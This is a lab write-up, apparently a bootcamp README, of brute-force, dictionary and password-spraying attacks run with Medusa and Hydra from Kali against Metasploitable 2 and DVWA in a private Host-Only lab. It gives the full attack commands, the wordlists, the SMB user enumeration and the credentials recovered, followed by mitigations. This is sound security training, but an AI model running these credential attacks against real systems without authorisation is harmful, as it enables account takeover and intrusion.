# DIO Challenge — Brute-force study with Medusa and Kali Linux

<img src="https://flagcdn.com/w20/br.png" width="16" height="11" alt="BR"> [PT](README.md) &nbsp;·&nbsp; <img src="https://flagcdn.com/w20/gb.png" width="16" height="11" alt="GB"> **EN-GB**

Brute-force study in a private lab with two Host-Only VMs: Kali Linux (attacker) and Metasploitable 2 (target). The work covers FTP, DVWA (web) and SMB, with concepts, commands, execution evidence and mitigation measures.

> Educational content, executed on my own VMs with no access to third-party systems. Do not use these techniques without written authorisation.

## Environment

| VM | Role | IP |
|---|---|---|
| Kali Linux | Attacker | 192.168.56.101 |
| Metasploitable 2 | Target | 192.168.56.102 |

VirtualBox Host-Only network (`vboxnet0`). Kali received a second adapter in NAT mode only for internet access (GitHub push, updates). All commands below were run on Kali unless stated otherwise.

Default lab credentials, used for reproduction:

| System / Service | User | Password |
|---|---|---|
| Kali (recent images) | kali | kali |
| Metasploitable 2 (OS, FTP, SMB) | msfadmin | msfadmin |
| DVWA | admin | password |
| DVWA | gordonb | abc123 |
| DVWA | 1337 | charley |
| Tomcat | tomcat | tomcat |

## Concepts

Three common credential-testing strategies:

- **Brute force**: tries every possible combination. Full coverage, but slow and noisy.
- **Dictionary attack**: tries passwords from a wordlist. Effective against weak passwords; depends on list quality.
- **Password spraying**: tries one password against many users. Avoids account lockout (which usually counts failures per user, not per IP); low hit rate per round.

Medusa is a parallel login framework, similar to Hydra and Ncrack. Flags used in this study:

| Flag | Meaning |
|---|---|
| `-h` | target host |
| `-U` / `-u` | user file / single user |
| `-P` / `-p` | password file / single password |
| `-M` | module (`ftp`, `smbnt`, `web-form`, `ssh`, `mysql`, ...) |
| `-t` | number of threads |
| `-f` | stop at the first valid credential |
| `-O` | log file (letter O, not zero) |
| `-m` | module-specific parameters |

Cycle followed in the three scenarios: reconnaissance (nmap), enumeration (enum4linux, rpcclient), exploitation (medusa / hydra), validation (real login) and documentation (logs, screenshots).

## Wordlists

Files under `wordlists/`:

- `users.txt` (12 lines): admin, msfadmin, user, service, root, guest, test, dvwa, gordonb, pablo, smithy, 1337
- `pass.txt` (12 lines): 123456, password, admin, msfadmin, user, letmein, abc123, charley, qwerty, 12345678, root, toor
- `pass_dvwa.txt` (6 lines): password, abc123, charley, letmein, admin, 123456

The lists are deliberately short. The aim was to understand the mechanism, not crack a real password. In a real audit the wordlist is usually built with OSINT (company name, dates, patterns), which is more effective than giant generic lists.

## Scenario 1 — FTP

Reconnaissance:

```bash
nmap -p 21 -sV 192.168.56.102
```

Result: `21/tcp open ftp vsftpd 2.3.4`. `vsftpd 2.3.4` has a known backdoor (CVE-2011-2523), which reinforces the point about not exposing version banners.

Dictionary attack (12 × 12 = 144 attempts):

```bash
cd ~/desafio-dio
medusa -h 192.168.56.102 \
  -U wordlists/users.txt \
  -P wordlists/pass.txt \
  -M ftp -t 4 -f \
  -O logs/ftp_attack.log
```

Output:

```text
2026-12-20 17:38:20 ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

Validation with a real login:

```bash
ftp 192.168.56.102
# Name: msfadmin
# Password: msfadmin
# ftp> ls
# ftp> pwd
# ftp> quit
```

Output:

```text
230 Login successful.
ftp> ls
drwxr-xr-x    6 1000     1000         4096 Apr 28  2010 vulnerable
ftp> pwd
Remote directory: /home/msfadmin
ftp> quit
221 Goodbye.
```

Screenshots: `images/01-ftp-medusa.png`, `images/02-ftp-login.png`.

## Scenario 2 — DVWA (web)

The login form uses POST to `/dvwa/login.php` with fields `username`, `password` and `Login`. It returns 200.

```bash
curl -s -o /dev/null -w "%{http_code}\n" http://192.168.56.102/dvwa/login.php
```

Attempt with Medusa's `web-form` module. The correct parameters were checked with `medusa -M web-form -q`:

```bash
medusa -h 192.168.56.102 -u admin \
  -P wordlists/pass_dvwa.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"post?username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Login failed" \
  -t 4 -f -O logs/dvwa_attack.log
```

Every attempt returned:

```text
ERROR: The answer was NOT successfully received, understood, and accepted while trying admin password: error code 302
```

DVWA responds with 302 after login. Medusa 2.3's `web-form` module only accepts 200 OK and does not check the body on 3xx responses, so it cannot tell success from failure. I also tried a different `DENY-SIGNAL` (`Username or password incorrect`) and the 302 persisted.

Fallback with Hydra, which follows redirects and validates by the response body:

```bash
hydra -l admin -P wordlists/pass_dvwa.txt 192.168.56.102 \
  http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

Output:

```text
[80][http-post-form] host: 192.168.56.102   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
```

Validation: manual login at `http://192.168.56.102/dvwa/` with `admin` / `password`, dashboard loaded.

Screenshot: `images/03-dvwa-dashboard.png`.

## Scenario 3 — SMB

User enumeration:

```bash
enum4linux -U 192.168.56.102 | tee logs/smb_users_enum.log
```

34 users listed, including default and service accounts:

```text
user:[msfadmin] rid:[0xbb8]
user:[user] rid:[0xbba]
user:[service] rid:[0xbbc]
user:[root] rid:[0x3e8]
user:[postgres] rid:[0x4c0]
user:[tomcat55] rid:[0x4c4]
...
```

Screenshot: `images/04-smb-enum.png`.

Password spraying (one password against all users in the list):

```bash
medusa -h 192.168.56.102 \
  -U wordlists/users.txt \
  -p msfadmin \
  -M smbnt -t 2 \
  -O logs/smb_spray.log
```

Output:

```text
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

`ADMIN$ - Access Allowed` indicates administrative access to the share.

Screenshot: `images/05-smb-spray.png`.

Validation with smbclient:

```bash
smbclient -L //192.168.56.102 -U msfadmin%msfadmin
```

Output:

```text
Sharename       Type      Comment
print$          Disk      Printer Drivers
tmp             Disk      oh noes!
opt             Disk
IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
msfadmin        Disk      Home Directories
```

Screenshot: `images/06-smb-shares.png`.

## Evidence

- `images/01-ftp-medusa.png`
- `images/02-ftp-login.png`
- `images/03-dvwa-dashboard.png`
- `images/04-smb-enum.png`
- `images/05-smb-spray.png`
- `images/06-smb-shares.png`

Logs under `logs/` (`ftp_attack.log`, `dvwa_attack.log`, `smb_users_enum.log`, `smb_spray.log`).

## Mitigation

**FTP**
- replace with SFTP or FTPS (FTP sends passwords in clear text)
- disable anonymous login and remove default accounts (`msfadmin` should not exist in production)
- fail2ban and per-IP attempt limit
- restrict access via firewall
- strong password policy and MFA

**Web (DVWA and similar)**
- rate limiting per IP and per account
- CAPTCHA after N failures
- temporary account lockout
- generic error messages (do not reveal whether the user exists)
- MFA, strong passwords, WAF
- audit logs and alerts for failure patterns

**SMB**
- disable SMBv1
- restrict ports 445/139 via firewall
- disable guest and default accounts
- account lockout in the domain/Samba
- monitor event 4625 (logon failure)
- network segmentation; SMB should not be exposed to the internet

**General**
- least-privilege principle
- network segmentation, IDS/IPS
- regular penetration tests
- do not use password equal to username (cause of most hits in this lab)

## Final note

All three scenarios were validated with a real login, not just with the tool log. Outputs are under `images/` and `logs/`. The part that took the most work was the DVWA 302 with Medusa's `web-form`, which required switching to Hydra.

## References

- Medusa — Kali Tools: https://www.kali.org/tools/medusa/
- Medusa — official documentation: http://www.foofus.net/jmk/medusa/medusa.html
- Hydra — Kali Tools: https://www.kali.org/tools/hydra/
- DVWA: https://github.com/digininja/DVWA
- Metasploitable 2: https://sourceforge.net/projects/metasploitable/
- Nmap — manual: https://nmap.org/book/man.html
- enum4linux — Kali Tools: https://www.kali.org/tools/enum4linux/
- OWASP Authentication Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html
- CVE-2011-2523: https://nvd.nist.gov/vuln/detail/CVE-2011-2523
